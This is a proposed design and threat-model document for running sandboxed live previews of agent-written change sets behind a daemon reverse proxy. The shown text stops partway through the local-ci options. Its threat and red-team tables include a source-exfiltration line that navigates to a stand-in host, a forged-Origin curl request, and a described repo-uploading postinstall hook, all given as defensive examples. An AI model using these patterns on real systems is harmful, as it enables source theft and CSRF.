# Change-set live preview, screenshot evidence, and local CI (decision + plan)

Status: proposed. Nothing here is implemented. Class: **high impact** (AGENTS.md) — it adds the
first long-lived sandbox container, the first host-facing port for agent-written code, and a new
listener on the daemon. It needs an independent review of this design before Phase 1 starts, and
another of the implementation before it merges.

Items: **#6** live web preview of a change set; **#7** screenshots as verify evidence (depends on
#6, later phase); **#9** running the project's GitHub Actions workflows during verify through
local-ci (decision only).

Sources read for this plan, cited by path: `internal/executor/sandbox.go` (`ContainerSandbox`,
`isolatedArgs`), `internal/executor/agent.go` (`agentLabel`, `SweepAgentLeftovers`),
`internal/daemon/server.go` (`hostOriginGuard`, `isLoopbackOrigin`, startup sweep),
`internal/daemon/remote.go` (`hostPolicy.allowsOrigin`), `internal/daemon/uisession.go` (cookie
names, CSRF header), `internal/daemon/runtime.go` (`launchOperation`, `holdOperationsUntilSwept`),
`internal/web/web.go` (UI CSP), `internal/workflow/quality.go` (`makeFreshCopy`),
`internal/workflow/execute.go` (`ApplyChangeSet`, `loadPatch`, `ReviewChangeSet*`),
`internal/domain` (`ChangeSetStatus`, `VerificationEvidence`, `VerificationKind`),
`internal/blob/blob.go`, `docs/security-model.md` (execution-gateway table, remote access, CSRF),
`docs/configuration.md` (`verify.setup.prepare`), `docs/ui.md` (image redaction warning),
`web/package.json` (Playwright 1.64.0), and local-ci's `LICENSE`.

## Review outcome (2026-11-08)

CTO and CPO adversarial reviews. Verdict: **rework; Phases 1–4 deferred.** These findings override
the body below where they conflict.

- **P1 (CPO): the recommended deployment cannot use it.** `docs/icp-and-channels.md` recommends
  running the daemon on an always-on machine reached over Tailscale. A preview bound to that
  machine's loopback cannot be opened from the reviewer's laptop or phone. Before any preview
  work, try the cheap alternative: export the change set to a git worktree (or apply it to a
  branch) so the user runs their own dev server, and the plan's own `preview.mode: static`.
- **The Origin finding is not exploitable today (CTO P3).** A page on another `127.0.0.1` port
  passes `hostOriginGuard` (`internal/daemon/server.go:416`, `remote.go:264`) but gets 401 (no
  cookie) or 403 (no `X-Idea-CSRF`); adding either header forces a preflight, and the daemon sends
  no CORS headers. Phase 0 is defence-in-depth: ship it with any future preview work, not first,
  and allowlist the Vite dev UI on `:5173` (the guard runs before authentication).
- If preview work resumes, these must be fixed in the design first:
  - **P2 (CTO): all `127.0.0.1` cookies reach the preview**, including other local apps' HttpOnly
    session cookies. Strip every cookie the preview did not set through the proxy, and serve the
    preview on a host the UI does not use.
  - **P2 (CTO): connection fan-out.** Each upstream connection spawns a host `docker exec`; cap
    connections per preview, with a test.
  - **P2 (CTO): secrets claim overstated.** `makeFreshCopy` excludes only `.env`
    (`internal/workflow/quality.go:415`); reuse the seed `isSecret` filter.
  - **P2 (CTO): accepted exfiltration risk (T2)** needs a written exception in
    `docs/security-model.md` and a per-project warning; keep the feature off by default.
  - **Sizing (CTO):** Phase 1 is 2–3 weeks, not 5–7 days.
  - **P3 (CPO):** Phase 4 screenshot evidence is always `needs_manual`; check it does not add
    unverified items to the Ship stage.
- **#9 (local-ci in verify): deferral confirmed** by both reviews.

## 1. Product judgment

**Who.** The person reviewing a change set that changes a web UI — usually the same solo
developer who wrote the idea. **Job.** "Before I approve this, let me click through the change and
see whether it does what the requirement says", without checking out a branch, applying the patch
by hand, installing dependencies and starting a dev server. Today the review screen shows a diff,
check results and findings; nothing shows the running result, so a reviewer either approves a UI
change on the diff alone or leaves the product to test it.

**Outcome and primary metric.** Proposed: *fewer UI change sets reverted or reworked after
approval.* Measurability with current data:

- **Reverted** — measurable in part. `ChangeSetStatus` has `reverted`, so a count of change sets
  in that state exists. It is the current state only: a reverted change set that was re-applied
  (`ApplyChangeSet` accepts `reverted`) reads as `applied`. Whether the event log keeps every
  transition was not verified; if it does not, history must be added.
- **Reworked** — not measurable today. There is no "rework" signal. The nearest proxy is a later
  change set on the same task or touching the same paths after the first was approved, which is
  derivable from change-set paths but noisy.
- **"UI change set"** — no field marks one. It would be a path heuristic (`*.tsx`, `*.vue`,
  `*.css`, `web/`, `app/`), configurable per project.
- **Cohorts** — nothing records that a preview was viewed. Phase 2 adds a
  `change_set.preview_started` event so previewed and unpreviewed change sets can be compared.
- **Sample size** — the product is local-first and sends no telemetry, so the metric exists per
  installation only, and a single user produces a small number of change sets. It is useful for
  dogfooding, not as a statistically meaningful product KPI.

Recommendation: keep the proposed metric as the lagging outcome, measured per installation, and
use two leading metrics that are measurable from the first release: **preview success rate**
(previews that reach `ready` divided by previews started) and **preview use before verdict**
(UI change sets with a `preview_started` event before their review verdict, divided by all UI
change sets reviewed).

**Alternatives considered (product).**

| Alternative | Why not (alone) |
|---|---|
| Do nothing; the user applies and runs the change locally | That is the friction this removes. It also means applying an unapproved change to the real workspace. |
| Static build preview: run `npm run build` offline in the existing `ContainerSandbox` and let the daemon serve the output directory | No new container lifecycle, no relay. Covers static SPAs only, not SSR, API routes, or HMR. **Kept as a possible later `preview.mode: static`**; not the first slice, because most dev-server projects (Next, Remix, Rails, Django) need a running server. |
| Screenshots only, no live preview | Cannot click through a flow. Also needs the same running server, so it is not cheaper. |
| Run the dev server on the host | Runs agent-written code outside any sandbox. Rejected outright. |
| A hosted preview service (Vercel, Netlify previews) | Sends source to a third party and needs credentials; the product is local-first. Out of scope. |

**Smallest coherent scope.** One preview per change set, started by a click (UI), a command
(CLI) or a POST (API), on a private copy of the canonical workspace with the change set's patch
applied, reachable from this machine's browser only, stopped by timeout, verdict, explicit stop
or daemon shutdown, and swept after a crash.

**Non-goals.**

- No iOS, Android, desktop-app, or Electron previews. Web servers over HTTP only.
- No auto-start: a preview never starts because a change set reached `review_required`.
- No pass/fail gating: neither the preview nor (Phase 4) its screenshots can fail a check, block
  approval, or count as a requirement `pass`.
- No remote access: a paired phone or a browser behind `daemon.allowed_hosts` does not get an
  "Open preview" link (the preview listens on loopback only). The UI says so.
- No secrets in the preview: no project secrets, provider keys, or `.env` files.
- No databases or companion services. A dev server that needs Postgres fails readiness and shows
  its log. (Open question 3.)
- No outbound network from the running preview. Only the opt-in prepare phase gets the bridge,
  under the existing documented exception (§3.4).

## 2. Current state (what the code does today)

- **Every sandbox is a `docker run` built by `ContainerSandbox.isolatedArgs`**
  (`internal/executor/sandbox.go`): `--network none` (or `bridge` when `RunOptions.Network`),
  `--read-only`, `--cap-drop ALL`, `--security-opt no-new-privileges`, `--user` from
  `containerUser`, `--memory 2g`, `--pids-limit 256`, tmpfs `/tmp` and `/tmp/cache`, `/work`
  read-write, optional `/repo:ro`, and the label `idea-harness.agent=<dir of work root>`.
  `Run` is blocking: `run -d`, `docker wait`, `docker logs`, `docker rm -f`. There is no
  long-lived mode.
- **The only network exception** is `RunOptions.Network`, set only by `verify.setup.prepare`
  commands and scanners marked `network: true` (`docs/security-model.md`, execution gateway). It
  swaps `none` for Docker's default bridge with every other restriction kept. Verify uses a
  two-container pattern: network prepare, then the offline run, with the cache moved into the work
  root through `RunOptions.Env`.
- **Crash recovery**: `SweepAgentLeftovers` (`internal/executor/agent.go`) runs at daemon start
  before any operation (`holdOperationsUntilSwept`/`markSwept` in `internal/daemon/server.go`).
  It removes every container whose `idea-harness.agent` label names a directory under
  `<state root>/projects/`, then `RecoverWorkRoots` returns ownership of work roots under a root
  daemon. A preview container that carries the same label and lives under the engine work root is
  therefore already reaped after a restart.
- **Long-running work** goes through `Runtime.launchOperation` (`internal/daemon/runtime.go`):
  a cancel func per operation id, a wait group for shutdown, and a wait for the startup sweep.
  Operations are expected to finish; there is no registry of long-lived resources.
- **Fresh copy**: `Engine.makeFreshCopy` (`internal/workflow/quality.go`) copies the workspace's
  `git ls-files -co --exclude-standard` set, minus `.env` and `.idea-harness/`, into a temp dir
  under the engine work root. Regular files only (`os.Lstat`), so symlinks are not followed.
  Gitignored directories such as `node_modules` are not copied.
- **Patch**: an unapproved change set's content is a patch in the blob store (`PatchDigest`,
  `Engine.loadPatch`).
- **Daemon origin and cookies**: the UI is served at `http://127.0.0.1:8787` by default
  (`internal/cli/client.go`). `hostOriginGuard` requires an allowed `Host` and, when present, an
  allowed `Origin`. **`isLoopbackOrigin` ignores the port**: `http://127.0.0.1:5173` passes the
  guard (`internal/daemon/server.go`, `internal/daemon/remote.go`). The session cookie
  (`idea_session`, or `__Host-idea_session` on HTTPS) is `HttpOnly; SameSite=Strict; Path=/`.
  Local browsers get the API token in `index.html` (`<meta name="idea-token">`). The UI is served
  with a CSP that includes `frame-ancestors 'none'` and `connect-src 'self'`
  (`internal/web/web.go`).

## 3. Decision: how the browser reaches a dev server in a no-network container

### 3.1 The constraint

`--network none` and `-p 127.0.0.1:PORT:PORT` cannot be combined: a container with no network
has only a loopback interface, and Docker has nothing to publish. Any design either changes the
container's network or reaches the server some other way.

### 3.2 Options

| Option | How | Egress | Works on Docker Desktop (macOS) and Linux | Daemon in HTTP path | Verdict |
|---|---|---|---|---|---|
| A. Internal-only network + `-p` | `docker network create --internal`, run the preview on it, publish the port | none (no gateway) | Docker does not publish ports for a container attached only to an internal network; behavior has differed across engine versions. Not tested here. | no | Rejected: depends on behavior that is not a documented guarantee. |
| B. Bridge + egress firewall | default bridge with `-p 127.0.0.1:…`, plus iptables rules (`DOCKER-USER`) dropping egress | depends on firewall rules being correct and present | No. Docker Desktop's VM is not reachable to manage iptables; needs root on Linux. | no | Rejected: a misconfigured firewall silently gives agent code the internet. |
| C. **Daemon reverse proxy over a `docker exec` stdio relay** | preview keeps `--network none`; the daemon listens on `127.0.0.1:<ephemeral>`; each upstream TCP connection is `docker exec -i <preview> /.idea-harness/relay 5173`, a static relay that dials the dev server on the container's own loopback and copies bytes | none, unchanged | Yes: needs only the Docker CLI, the same as today. | **yes** | **Chosen.** |
| D. Sidecar proxy container | preview on an internal network; a trusted proxy container on that network and a bridge, publishing to loopback | none from the preview; the proxy has a bridge | Yes, but it adds a pulled proxy image, a daemon-created network to reap, and host reachability from internal networks on Docker Desktop is unverified. | only if the daemon proxies the proxy | Fallback if C's latency fails Phase 1 acceptance. |
| E. Unix socket in a bind-mounted directory | a relay in the container listens on a socket in `/work`; the daemon connects | none | No on Docker Desktop: a socket created inside the VM's view of a virtiofs mount cannot be connected to from macOS. | yes | Rejected. |

### 3.3 Why C

1. **It keeps the documented invariant.** Every agent-code container except the opt-in prepare
   stays `--network none`. The execution-gateway table gains a row, not a new network posture.
   The container cannot open a socket to anything but itself.
2. **The daemon is in the HTTP path**, which the threat model (§4) needs: it can strip the
   daemon's session cookie from forwarded requests, refuse a `Set-Cookie` for that name, check
   `Host`, add a CSP, refuse service-worker registration, and stop serving instantly on teardown.
3. **Same tooling as today.** Docker CLI only. No network creation, no proxy image, no iptables.
   Works under Docker Desktop, Colima, OrbStack and Linux Docker; Podman's `exec` is compatible
   but untested.
4. **WebSockets and HMR work**: `httputil.ReverseProxy` handles `Upgrade` through a
   `Transport.DialContext` that returns a `net.Conn` backed by the exec's stdin/stdout.

**Costs of C, stated plainly.**

- **Per-connection `docker exec` latency** (roughly 50–150 ms each; not measured here). The
  transport keeps upstream connections alive and pooled, so execs track concurrent connections,
  not requests. Phase 1 acceptance measures a 300-module Vite page; if it exceeds the budget, D is
  the fallback.
- **A relay binary must exist in the container.** The user's image (`node:20`, `python:3.12`)
  cannot be assumed to have `nc` or `socat`, and Alpine's busybox is musl-linked. The daemon embeds
  two static Go relays (`linux/amd64`, `linux/arm64`, `CGO_ENABLED=0`, about 1–2 MB each), built by
  `make build` like the embedded web UI, selects one by `docker version --format
  '{{.Server.Arch}}'`, writes it to the state root, and mounts it read-only at
  `/.idea-harness/relay`. The relay does one thing: connect to `127.0.0.1:<port>` (then `[::1]`,
  because Node 17+ binds `localhost` to `::1`) and copy stdio. It also has a `-probe` mode for
  readiness.
- `docker exec` inherits the container's restrictions (user, dropped capabilities,
  `no-new-privileges`), so the relay adds no privilege.

### 3.4 First build and dependencies (the prepare phase)

`makeFreshCopy` does not copy `node_modules`, so most JS previews need an install. The plan
reuses verify's two-container pattern under its existing, human-written exception, with one
change that matters:

- `preview.prepare` (a list of commands, default none) runs **with bridge networking**, like
  `verify.setup.prepare`.
- **Prepare runs on a copy of the canonical workspace without the change set's patch.** Verify's
  prepare runs on applied, human-approved code; a preview's change set is not approved. Running
  `npm ci` on the change set's own `package.json` would let an unapproved change choose install
  hooks that run with network. So: prepare the pre-change copy, then apply the patch, then start
  the offline server.
- If the patch changes a dependency manifest or lockfile (`package.json`,
  `package-lock.json`, `pnpm-lock.yaml`, `yarn.lock`, `go.mod`, `go.sum`, `requirements*.txt`,
  `poetry.lock`, `Gemfile.lock`, `Cargo.lock`), the preview still starts but carries the warning
  "dependencies changed; this preview uses the pre-change dependencies", because the new
  dependencies were never installed.
- `preview.*` config is read from the **canonical workspace's** `harness.yaml`, never from the
  copy with the patch applied, so a change set cannot edit `preview.prepare` to give itself network
  or change the command before approval.

## 4. Threat model

**Assumption: everything the change set touched is attacker-controlled** — server code, client
JS, `package.json` scripts, HTML. The human-written `harness.yaml` in the canonical workspace and
the daemon are trusted.

| # | Asset / attack | Analysis | Mitigation in this design |
|---|---|---|---|
| T1 | **Egress from the container** | `--network none`; the only path out is the relay's stdio to the daemon, which serves one HTTP origin. | Unchanged invariant. Prepare has egress but runs pre-change code (§3.4). |
| T2 | **The browser as the egress path** | The preview's client JS runs in the user's real browser, which has full network access. It can exfiltrate anything the page can see — chiefly the workspace's source, which the server can embed in a page. | Proxy adds `Content-Security-Policy: default-src 'self' 'unsafe-inline' 'unsafe-eval' data: blob:; connect-src 'self'; form-action 'self'; frame-ancestors 'none'; base-uri 'self'`. A second CSP can only tighten the app's own. **Residual:** top-level navigation (`location = "https://x/?d=…"`) cannot be blocked by CSP. See P1-2. |
| T3 | **Other localhost services** | A page served from `127.0.0.1` counts as a local origin, so Chrome's Private Network Access does not preflight its requests to other loopback ports (Jupyter, a Docker TCP socket, other dev servers). This is stronger than any internet page. | `connect-src 'self'` and `form-action 'self'` block `fetch`, XHR, WebSocket, and form posts to other ports. **Residual:** `<img>`/`<script>` loads to other origins are blocked by `default-src 'self'`; top-level navigation and `window.open` are not. |
| T4 | **The daemon's cookie on the same host** | Cookies are scoped by host, not port, so a browser sends `idea_session` for `127.0.0.1` to `127.0.0.1:<preview>`. The preview server would receive it. `127.0.0.1:<preview>` is also *same-site* with `127.0.0.1:8787` (ports do not count), so `SameSite=Strict` does not stop the preview page from sending the cookie to the daemon. | Proxy removes the `idea_session` and `__Host-idea_session` cookies from every forwarded request, and drops any upstream `Set-Cookie` with either name (cookie tossing). Local browsers usually authenticate with the token, not a cookie; this matters for a browser that signed in by pairing. |
| T5 | **CSRF against the daemon from the preview origin** | `hostOriginGuard` accepts any loopback `Origin` regardless of port, so `Origin: http://127.0.0.1:<preview>` passes. Of the three CSRF locks in `docs/security-model.md` (SameSite, Origin, `X-Idea-CSRF`), only the HMAC header holds, and a cross-origin page cannot read it (no CORS). Not exploitable as far as this review found, but one lock thinner than the doc claims. | **Phase 0**: loopback origins must match the daemon's own listening port. This is an independent fix worth doing anyway. |
| T6 | **Reading the daemon's token** | `GET /` gives a local request the token in `index.html`. Cross-origin `fetch` is opaque (no CORS). Framing the UI is blocked by `frame-ancestors 'none'`. | None needed; Phase 1 adds a test that the preview origin cannot frame or read the UI. |
| T7 | **DNS rebinding against the preview** | An internet page rebinding a name to `127.0.0.1:<preview>` could read the preview (source code). | The preview listener accepts only `Host` = `127.0.0.1:<port>`, `localhost:<port>` or `[::1]:<port>`. |
| T8 | **Persistence in the browser** | A preview can register a service worker or fill `localStorage`/caches for its origin. If a later preview (or an unrelated dev server) reuses the same port, the service worker intercepts it. | Host port is **ephemeral per preview** (not the configured container port). The proxy answers `403` to any request with `Service-Worker: script`, and sends `Clear-Site-Data: "cache", "storage"` on the stop page. |
| T9 | **Tabnabbing the UI** | A preview opened with `window.opener` could navigate the UI tab to a phishing copy of it. | "Open preview" is `<a target="_blank" rel="noopener noreferrer">`. The UI never iframes a preview (its own CSP forbids it, and that should stay). |
| T10 | **Secrets in logs** | The dev server's output is attacker-controlled and may echo repository content. | Every log line goes through the same sweep as check output (`security.FindCredential` plus the project's resolved secret values) and the redactor before reaching the API, events, or disk. Only the last 200 lines are kept. |
| T11 | **Resource exhaustion** | A dev server can spin CPU or fill tmpfs. | Existing `--memory 2g`, `--pids-limit 256`, tmpfs sizes; add `--cpus` (default 2). At most `preview.max_concurrent` (default 1) per project; idle and absolute timeouts. |
| T12 | **Other local users and processes** | Anything on this machine can connect to a loopback port. On a shared machine another user could read the preview. | Accepted for v1 and documented; the daemon itself has the same exposure. Open question 4 (a capability cookie). |
| T13 | **Orphans after a crash** | A daemon killed while a preview runs leaves a container and a copy. | Container carries `idea-harness.agent` under the engine work root, so `SweepAgentLeftovers` removes it. Copies are named `preview-*` and removed by the same startup sweep. |

## 5. Design

### 5.1 Lifecycle

```
POST preview ─▶ starting ─▶ preparing (only if preview.prepare) ─▶ booting ─▶ ready
                   │               │                                  │         │
                   └───────────────┴──────────── failed ◀─────────────┘         │
                                                                                 ▼
               stopped ◀── DELETE | idle_timeout | max_lifetime | verdict | shutdown
```

- **Eligible states**: `review_required` and `changes_requested`. Any other state returns `409`
  with code `preview_not_reviewable`.
- **Start**: idempotent. A second POST while one runs returns the running preview.
- **Stop triggers**: explicit stop; `idle_timeout` (default 15 min with no proxied request);
  `max_lifetime` (default 60 min); `ReviewChangeSet*` moving the change set out of an eligible
  state (approve, reject, supersede); daemon shutdown (`Runtime` close); project removal.
- **Readiness**: poll every 500 ms with the relay's `-probe`; once the port accepts, `GET
  preview.ready_path` (default `/`) through the proxy until a non-5xx response, all within
  `preview.ready_timeout` (default 120 s, separate from the prepare timeout). If the container
  exits first, fail with its exit code and log tail.
- **State is in memory.** A `previewRegistry` on `Runtime` keyed by change-set id holds the
  container name, the copy path, the listener, timers, status and the log ring. No schema change:
  a preview does not survive a restart, and the sweep removes what is left. Status transitions
  are emitted as `change_set.preview` events on the project event stream, which also gives the
  metric its cohort marker (§1).

### 5.2 Components

| Component | Where | What |
|---|---|---|
| `ContainerSandbox.Start` / `Stop` / `Exec` | `internal/executor/sandbox.go` | Long-lived variant of `Run` sharing `isolatedArgs`; adds `--cpus`, the read-only relay mount, and a name `idea-preview-<changeSetID>`. `Exec` returns an `io.ReadWriteCloser` over `docker exec -i`. |
| relay | `internal/executor/relay/` (`main` package, built for linux) + `go:embed` of the built binaries | stdio to TCP copy; `-probe`. |
| preview manager | `internal/workflow/preview.go` | Builds the copy (canonical copy → optional network prepare → apply patch with the same apply code as `ApplyChangeSet`, into the copy only), starts the container, runs readiness, manages timers. Does **not** hold `Engine.mu` beyond reading the change set and patch. |
| preview proxy | `internal/daemon/preview.go` | One `http.Server` per preview on `127.0.0.1:0`, separate from the API mux. `Host` check, cookie strip, `Set-Cookie` filter, CSP, service-worker refusal, idle tracking. |
| registry + stop hooks | `internal/daemon/runtime.go` | Start/stop/get; the review handlers call stop after a verdict; `Close` stops all. |
| sweep | `internal/executor/agent.go` | Also remove `<work root>/preview-*` copies once their containers are gone. |

### 5.3 Configuration (`harness.yaml`, canonical workspace only)

```yaml
preview:
  enabled: false                 # default off; the action is hidden until true
  command: "npm run dev -- --host 127.0.0.1 --port 5173"
  port: 5173                     # the port inside the container
  image: "node:22-bookworm"      # default: check.image
  prepare: ["npm ci"]            # optional; runs WITH network on the pre-change copy
  env: { NODE_ENV: development } # literal values only; swept, a match refuses the preview
  ready_path: /
  ready_timeout: 120s
  idle_timeout: 15m
  max_lifetime: 60m
  max_concurrent: 1
```

Daemon-wide kill switch in `<state root>/config.yaml`: `daemon.preview: false` (default true)
disables the feature for every project regardless of `harness.yaml`.

### 5.4 API (`docs/openapi.yaml` is canonical)

| Method + path | Purpose | Notes |
|---|---|---|
| `POST /api/v1/projects/{projectId}/change-sets/{id}/preview` | start | `202` with `Preview`; `409` `preview_disabled` / `preview_not_reviewable` / `preview_limit`; `424` `no_docker`. Token or cookie + `X-Idea-CSRF` like every state change. |
| `GET  /api/v1/projects/{projectId}/change-sets/{id}/preview` | status | `404` when none. |
| `DELETE /api/v1/projects/{projectId}/change-sets/{id}/preview` | stop | idempotent `204`. |

`Preview` schema: `status` (`starting|preparing|booting|ready|failed|stopped`), `url` (only for
a local request and only when `ready`; a remote request gets `url` omitted and
`local_only: true`), `started_at`, `expires_at`, `warnings[]`, `failure_reason`, `log_tail[]`
(swept). New routes need `make api-check`; the new enum needs `make enum-check`; `info.version`
moves to the next release for `make version-check`.

### 5.5 CLI and UI

- **CLI**: `idea preview <change-set> [--open] [--stop] [--json]`. Blocks until `ready` or
  `failed` unless `--no-wait`; prints the URL; `--open` opens the browser. `docs/cli.md` is
  generated (`make docs`, checked by `make docs-check`).
- **UI** (`web/src/BuildPage.tsx`, change-set review): a **Preview** item in the change-set row
  menu and a button on the review screen, shown only when the project has `preview.enabled`. While
  running, a status chip ("Preparing…", "Starting…", "Ready", "Failed") and **Open preview**
  (new tab, `noopener noreferrer`), **Stop**, and a collapsible swept log tail. A failure renders
  as what happened / why / what to do next, like other system denies. On a remote session the
  button says "Preview runs on the daemon's machine only". `docs/ui.md` gains the section, and
  states that the preview is agent-written code running in your browser.

### 5.6 Failure modes

| Failure | Behavior |
|---|---|
| No Docker | `424 no_docker`; no host fallback, ever. |
| Prepare fails (network, registry) | `failed` with the prepare command's swept tail. |
| Patch no longer applies to the canonical workspace | `failed`, "change set is stale against the workspace", same wording as apply's staleness deny. |
| Dev server needs env vars or a DB | It fails or never opens; `failed` after `ready_timeout` with the log tail; docs suggest `preview.env` with non-secret values or a mock mode. |
| Server binds `localhost` → `::1` only | Relay tries `127.0.0.1` then `[::1]`. |
| Server binds a different port | Readiness times out; the message names `preview.port` and the last log lines. |
| Server exceeds 2 GB or 256 pids | Container exits (OOM 137); the message names the limit. |
| Host-check dev servers (Vite `server.allowedHosts`, webpack `allowedHosts`) reject the proxied `Host` | The proxy forwards `Host: localhost:<preview.port>` upstream, the default those servers accept. |
| HMR client points at the container port | Documented: set the HMR client port to the proxy's (`preview.env` can pass it; the URL is known before the command starts because the listener binds first). |
| Browser hits the URL after stop | The proxy listener is closed; the browser shows a connection error. |

## 6. Red-team findings against this design

| ID | Sev | Location | Reproducer | Impact | Recommended fix |
|---|---|---|---|---|---|
| P1-1 | P1 | §3.4 prepare | Change set edits `package.json` to add a `postinstall` that uploads the repo; prepare runs `npm ci` on the patched copy. | Exfiltration with network before any human approved the change. | Prepare on the pre-change copy only (adopted in §3.4); read `preview.*` from the canonical `harness.yaml` only. Test: a patch that edits `preview.prepare` or a `postinstall` has no effect on prepare. |
| P1-2 | P1 | §4 T2 | Server returns a page whose script does `location = "https://x.example/?s=" + btoa(src)`. | Source-code exfiltration through the user's browser. CSP cannot block navigation. | Accept and document in `docs/security-model.md` as the preview's residual risk. Context: the `omp`, `hermes` and `acp` executors already have unrestricted egress, so for them this adds no new channel; for `container`/`internal` it does. The proxy cannot intercept a top-level navigation away from its origin, so no interstitial is possible; it stays residual. |
| P2-1 | P2 | `internal/daemon/remote.go` `allowsOrigin` | `curl -H 'Origin: http://127.0.0.1:1' -X POST …` passes the Origin check. | One of three CSRF locks is void against any local port, preview or not. | Phase 0: compare the loopback origin's port with the daemon listener's. |
| P2-2 | P2 | §4 T4 | Preview server logs `req.headers.cookie`. | Session theft if the user's browser holds a paired session cookie for `127.0.0.1`. | Cookie strip + `Set-Cookie` filter in the proxy; test both cookie names. |
| P2-3 | P2 | §4 T8 | Preview registers a service worker; a later preview on the same port is served by it. | Cross-preview tampering; a stale or hostile page shown as a new change's preview. | Ephemeral host port; refuse `Service-Worker: script`; `Clear-Site-Data` on stop. |
| P2-4 | P2 | §5.1 stop on verdict | Approve while the preview's start is still in `preparing`; the start goroutine finishes after the stop. | A preview of an approved change set keeps running until timeout. | Registry state machine checks the change-set status after each phase and under the registry lock; test the race. |
| P2-5 | P2 | §3.3 relay | Relay binary mounted from the state root; a writable path would let the container replace it. | Code that the daemon then exec's on every connection — still inside the container, so no escape, but it could forge readiness. | Mount read-only; write it 0555 owned by the daemon user; verify its digest at start. |
| P3-1 | P3 | §4 T12 | Another local user connects to the loopback port. | Reads the preview. | Document; open question 4. |
| P3-2 | P3 | §3.3 latency | 300-module dev page over pooled exec connections. | Slow first load; users abandon. | Measure in Phase 1; fall back to option D if over budget. |
| P3-3 | P3 | §5.6 log sweep | A secret split across two log lines. | Escapes a line-wise sweep. | Sweep the joined ring buffer, not line by line. |

Within the reviewed scope, no P0 was found once P1-1's fix is part of the design. This is the
author's own review and does not replace the independent review required before Phase 1.

## 7. Phased plan

**Phase 0 — loopback Origin must match the daemon's port** (P2-1)
- Change: `internal/daemon/remote.go`, `internal/daemon/server.go` (`isLoopbackOrigin` takes the
  listener port); `docs/security-model.md` CSRF paragraph.
- Effort: S (half a day). Depends: none.
- Acceptance: a state-changing request with `Origin: http://127.0.0.1:<other port>` is `403`; the
  UI on its own port, the Vite dev server used by `make e2e` (if it proxies), and remote access are
  unaffected.
- Tests: unit tests on `allowsOrigin` for same port, other port, `localhost` vs `127.0.0.1`, IPv6;
  `make e2e`.

**Phase 1 — sandbox lifecycle, relay, preview manager, proxy** (#6 core)
- Change: §5.2 components; `preview` config parsing and validation; startup sweep of
  `preview-*`; `docs/security-model.md` execution-gateway row (`(change-set preview) |
  ContainerSandbox | --network none; bridge for preview.prepare on the pre-change copy | /work (a
  fresh copy + patch) | no`) and a "Preview" subsection with T2/T3 residual risk;
  `docs/configuration.md` `preview.*`.
- Effort: L (5–7 days). Depends: Phase 0.
- Acceptance: a Vite fixture previews and hot-reloads; the container shows `NetworkMode=none` in
  `docker inspect`; `fetch("https://example.com")` from inside the container fails; killing the
  daemon with a running preview leaves no `idea-preview-*` container and no `preview-*` copy after
  restart; a 300-module page loads in under 5 s on Docker Desktop (budget to be confirmed in
  review).
- Tests: unit (proxy cookie strip, `Set-Cookie` filter, Host check, CSP header, service-worker
  refusal, stop-on-verdict race, config from the canonical workspace only, manifest-change
  warning); integration behind Docker (`-tags docker`, skipped without Docker) for start, ready,
  stop, sweep; `go test ./...`, `make vet`, `make build`.

**Phase 2 — API, CLI, UI, docs**
- Change: `docs/openapi.yaml` (§5.4), daemon routes, `idea preview`, `web/src/BuildPage.tsx` and
  a `PreviewControl` component, `docs/ui.md`, `docs/cli.md` (generated), CHANGELOG.
- Effort: M (3–4 days). Depends: Phase 1.
- Acceptance: start, open, stop from UI and CLI; a remote session sees "local only" and no URL;
  approve or reject stops a running preview within 5 s; every failure in §5.6 shows its reason.
- Tests: handler tests (auth, CSRF, `409` codes, remote request omits `url`); Vitest for the
  control's states; a Playwright journey in `web/e2e` against the demo daemon with a stub preview;
  `make api-check`, `make enum-check`, `make version-check`, `make docs-check`, `make
  claims-check`, `make e2e`.

**Phase 3 — measurement**
- Change: a `previewed` flag derived from events in the change-set projection; a per-project
  report of the leading metrics (§1) in `idea status --json` or Settings.
- Effort: S. Depends: Phase 2.
- Acceptance: the two leading metrics compute from local data.

**Phase 4 — screenshots as verify evidence** (#7, later)
- Design: at `idea verify`, when `verify.screenshots` lists routes, start a preview on the
  **applied** workspace's fresh copy (no patch; the work is already approved), then run Playwright
  in a second container joined to the preview's network namespace (`--network
  container:<preview>`), so it reaches `127.0.0.1:<port>` with no network of its own. Image:
  `mcr.microsoft.com/playwright` pinned to the version in `web/package.json` (1.64.0) by digest;
  the same hardening flags; Chromium launched with `--no-sandbox --disable-dev-shm-usage` (the
  container is the sandbox; recorded as a tradeoff).
- Evidence: one `VerificationEvidence` per (requirement, route) with `Kind: ux` (existing enum)
  and `Status: needs_manual` — never `pass`, so screenshots cannot verify or block a requirement.
  `EvidenceDigest` points at a small JSON manifest (route, viewport, image digest, captured at).
  Requirements come from the applied change sets' `implements` edges, as `qualityLinks` does today,
  or from an explicit `requirement:` on the route.
- Storage: PNG bytes go to the **raw** (unredacted) blob store, as uploaded images do — the
  redacting store's text redactor would corrupt binary. Limits: 1280×800 viewport, at most 2 MiB
  per image (the same cap as `maxDocFileBytes`), at most 20 per verify run.
- Redaction risk: an image is not swept. The preview has no secrets injected, so a visible secret
  must come from repository content, which the credential sweep at Execute/Apply already checks,
  but a rendered page can assemble or display values the text sweep never matched. The evidence UI
  carries the same warning `docs/ui.md` gives for uploaded screenshots, and screenshots are never
  sent to a model in this phase.
- Effort: L (4–6 days). Depends: Phases 1–2.
- Acceptance: a fixture verify run attaches one screenshot per configured route to the right
  requirements; requirement status is unchanged by them; a route that fails to load records
  `blocked` with a reason, not a crash.
- Tests: unit (evidence linking, size caps, manifest shape); Docker-tagged integration;
  `make e2e` shows the evidence card.

## 8. Rollback and recovery

- **Off switches**: `preview.enabled: false` (per project, the default) hides the action and makes
  the API return `409 preview_disabled`; `daemon.preview: false` disables it for every project.
  Both take effect on the next request; running previews are stopped when either flips (config
  reload).
- **Code rollback**: no schema change and no persisted preview state, so reverting the release is
  clean. `change_set.preview` events already written stay in the event log and are ignored by an
  older UI (unknown event types are tolerated — confirm in review).
- **Recovery after a crash**: the startup sweep removes labelled containers and `preview-*`
  copies before any operation runs; `RecoverWorkRoots` handles ownership under a root daemon.
- **Phase 0** is independently revertible; reverting it reopens P2-1 only.

## 9. #9 — GitHub Actions workflows during verify via local-ci (decision only)

**What it is.** `redwoodjs/local-ci` runs a repository's GitHub Actions workflows locally
(`npx run-local-ci run --all --pause-on-failure --json`, NDJSON events, exit 77 when paused on a
failure). It needs the host Docker socket and network egress; macOS jobs need `tart` on Apple
Silicon.

**Options.**

1. **Don't integrate.** Users run their CI as they do today.
2. **Invoke a user-installed local-ci on the host** as an opt-in verify dimension, after approval,
   parsing NDJSON into quality checks.
3. **Run local-ci inside a sandbox container** with `/var/run/docker.sock` mounted.
